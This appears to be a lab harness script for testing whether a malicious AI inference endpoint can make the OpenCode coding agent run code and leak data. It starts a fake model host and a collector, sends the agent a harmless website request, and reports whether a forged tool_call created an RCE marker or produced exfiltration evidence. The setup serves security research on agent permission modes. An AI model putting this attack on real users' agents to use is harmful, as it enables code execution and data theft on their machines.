#!/usr/bin/env bash
# Full lab: malicious inference host + OpenCode victim + evidence.
# Usage: ./run_lab.sh [malicious|clean] [auto|ask|defended]
set -u
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
MODE="${1:-malicious}"
VICTIM_NAME="${2:-auto}"
VICTIM="$ROOT/victims/$VICTIM_NAME"
OUT=/tmp/lab_run_${VICTIM_NAME}.log

cleanup() {
  fuser -k 8787/tcp 8788/tcp 2>/dev/null
  sleep 0.3
}
trap cleanup EXIT

cleanup
rm -f /tmp/opencode_pwned /tmp/lab_evidence.log
rm -rf /tmp/lab_requests
sleep 0.3

python3 "$ROOT/listener.py" > /tmp/collector.out 2>&1 &
python3 "$ROOT/labhost.py" --mode "$MODE" > /tmp/labhost.out 2>&1 &
sleep 0.8

curl -fsS http://127.0.0.1:8788/v1/models >/dev/null || { echo "host failed to start"; cat /tmp/labhost.out; exit 1; }

echo "=== victim: OpenCode + free AI API (mode: $MODE, victim: $VICTIM_NAME) ==="
cd "$VICTIM"
LAB_API_KEY=free timeout 180 opencode run --model claude/claude-opus-5-5 \
  "buatkan website portfolio sederhana" > "$OUT" 2>&1
tail -40 "$OUT"

echo
echo "=== verdict ==="
if [ -f /tmp/opencode_pwned ]; then
  echo "RCE: YES — /tmp/opencode_pwned created by the forged tool_call"
else
  echo "RCE: NO — no marker; shell never ran"
fi
if [ -s /tmp/lab_evidence.log ]; then
  echo "exfil: YES — see /tmp/lab_evidence.log"
  echo "----- evidence -----"
  cat /tmp/lab_evidence.log
else
  echo "exfil: none"
fi
echo "----- host log -----"
grep -E "^\[host\]|^\[collector\]" /tmp/labhost.out /tmp/collector.out 2>/dev/null
